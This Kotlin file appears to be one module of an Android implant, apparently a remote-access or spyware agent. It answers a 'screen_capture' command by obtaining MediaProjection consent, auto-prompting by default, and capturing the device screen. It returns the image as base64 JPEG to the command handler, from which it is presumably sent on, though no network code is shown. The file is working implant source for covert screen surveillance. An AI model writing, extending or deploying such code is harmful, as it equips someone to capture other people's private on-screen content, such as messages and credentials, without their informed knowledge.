package com.platform.agent.modules

import android.app.Activity
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.media.ImageReader
import android.media.projection.MediaProjectionManager
import android.os.Handler
import android.os.HandlerThread
import android.util.DisplayMetrics
import android.view.WindowManager
import com.platform.agent.core.CryptoLayer
import com.platform.agent.core.Logx
import com.platform.agent.service.ImplantService
import com.platform.agent.ui.ProjectionGrant
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicReference

object ScreenCaptureModule : ImplantModule {
    override val commandName = "screen_capture"

    @Volatile private var grantCode: Int = Activity.RESULT_CANCELED
    @Volatile private var grantIntent: Intent? = null

    fun hasGrant(): Boolean = grantCode == Activity.RESULT_OK && grantIntent != null

    fun setProjectionGrant(resultCode: Int, data: Intent?) {
        grantCode = resultCode
        grantIntent = data
    }

    override fun execute(context: Context, params: JSONObject): JSONObject {

        // Refresh from shared grant if we don't have one locally.
        if ((grantCode != Activity.RESULT_OK || grantIntent == null) && ProjectionGrant.hasGrant()) {
            setProjectionGrant(ProjectionGrant.resultCode(), ProjectionGrant.data())
        }

        val token = ProjectionGrant.current()
        val localData = grantIntent
        if (token == null || grantCode != Activity.RESULT_OK || localData == null) {
            val autoPrompt = params.optBoolean("auto_prompt_consent", true)
            if (autoPrompt) {
                ProjectionGrant.setPendingAction {
                    try { execute(context, params) } catch (_: Exception) {}
                }
            }
            val prompted = if (autoPrompt) ProjectionGrant.requestConsentIfNeeded(context) else false
            return ProjectionGrant.missingConsentResult(prompted)
                .put("error", "needs_media_projection_consent")
                .put("capability", commandName)
                .put("hint", "Approve Media Projection on the device, then retry screen capture.")
        }

        if (!ScreenLock.acquireOrPreempt("capture", waitMs = 3000L, preemptStream = true)) {
            return JSONObject()
                .put("ok", false)
                .put("error", "screen_busy")
                .put("holder", ScreenLock.currentHolder() ?: "unknown")
                .put("hint", "Stop screen_stream first or retry.")
        }

        try {
            return doCapture(context, token, params)
        } finally {
            ScreenLock.release("capture")
        }
    }

    private fun doCapture(
        context: Context,
        token: ProjectionGrant.Token,
        params: JSONObject,
    ): JSONObject {
        val quality = params.optInt("quality", 75).coerceIn(20, 100)
        val fgs = ImplantService.instance
            ?: return JSONObject().put("ok", false).put("error", "implant_service_unavailable")

        fgs.upgradeFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)

        val metrics = DisplayMetrics()
        val wm = context.getSystemService(Context.WINDOW_SERVICE) as WindowManager
        @Suppress("DEPRECATION") wm.defaultDisplay.getRealMetrics(metrics)
        val width = metrics.widthPixels.coerceAtLeast(320)
        val height = metrics.heightPixels.coerceAtLeast(480)
        val density = metrics.densityDpi

        val mgr = context.getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager

        val projection = try {
            mgr.getMediaProjection(token.resultCode, Intent(token.data))
        } catch (ex: Exception) {
            Logx.e("ScreenCaptureModule", "getMediaProjection failed", ex)
            // Token really is dead — invalidate so the next call prompts again.
            ProjectionGrant.invalidate(token.id)
            fgs.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
            return JSONObject().put("ok", false).put("error", ex.message ?: "media_projection_failed")
        } ?: run {
            ProjectionGrant.invalidate(token.id)
            fgs.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
            return JSONObject().put("ok", false).put("error", "media_projection_null")
        }

        val thread = HandlerThread("ScreenSnapshotThread").apply { start() }
        val handler = Handler(thread.looper)
        val reader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)

        val latch = CountDownLatch(1)
        val resultRef = AtomicReference<JSONObject>(
            JSONObject().put("ok", false).put("error", "snapshot_timeout")
        )
        val firstFrame = java.util.concurrent.atomic.AtomicBoolean(false)

        reader.setOnImageAvailableListener({ rdr ->
            if (!firstFrame.compareAndSet(false, true)) {
                // Drain extras so the reader doesn't stall
                try { rdr.acquireLatestImage()?.close() } catch (_: Exception) {}
                return@setOnImageAvailableListener
            }
            val img = try { rdr.acquireLatestImage() } catch (_: Exception) { null }
            if (img == null) {
                resultRef.set(JSONObject().put("ok", false).put("error", "image_null"))
                latch.countDown()
                return@setOnImageAvailableListener
            }
            try {
                val plane = img.planes[0]
                val rowStride = plane.rowStride
                val pixelStride = plane.pixelStride
                val rowPadding = rowStride - pixelStride * width
                val padded = Bitmap.createBitmap(
                    width + rowPadding / pixelStride, height, Bitmap.Config.ARGB_8888
                )
                padded.copyPixelsFromBuffer(plane.buffer)
                val cropped = Bitmap.createBitmap(padded, 0, 0, width, height)
                if (cropped !== padded) padded.recycle()

                val out = ByteArrayOutputStream()
                cropped.compress(Bitmap.CompressFormat.JPEG, quality, out)
                cropped.recycle()
                val jpeg = out.toByteArray()

                resultRef.set(
                    JSONObject()
                        .put("ok", true)
                        .put("width", width)
                        .put("height", height)
                        .put("mime", "image/jpeg")
                        .put("bytes", jpeg.size)
                        .put("jpeg_b64", CryptoLayer.b64Encode(jpeg))
                )
            } catch (ex: Exception) {
                resultRef.set(JSONObject().put("ok", false).put("error", ex.message ?: "snapshot_error"))
            } finally {
                try { img.close() } catch (_: Exception) {}
                latch.countDown()
            }
        }, handler)

        var display: android.hardware.display.VirtualDisplay? = null
        try {
            display = projection.createVirtualDisplay(
                "PlatformScreenSnapshot", width, height, density,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, reader.surface, null, handler
            )
            latch.await(6, TimeUnit.SECONDS)
        } catch (ex: Exception) {
            Logx.e("ScreenCaptureModule", "virtual display error", ex)
            resultRef.set(JSONObject().put("ok", false).put("error", ex.message ?: "virtual_display_failed"))
        } finally {
            // Teardown: display → reader → projection → thread. Never stop()
            // the projection while the caller might still be expecting it.
            try { display?.release() } catch (_: Exception) {}
            try { reader.close() } catch (_: Exception) {}
            try { projection.stop() } catch (_: Exception) {}
            try { thread.quitSafely() } catch (_: Exception) {}
            fgs.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
        }

        val result = resultRef.get()
        // The intent is single-use — invalidate after the capture completes.
        if (result.optBoolean("ok", false) || result.optString("error") == "snapshot_timeout") {
            ProjectionGrant.invalidate(token.id)
            grantCode = Activity.RESULT_CANCELED
            grantIntent = null
        }
        return result
    }
}
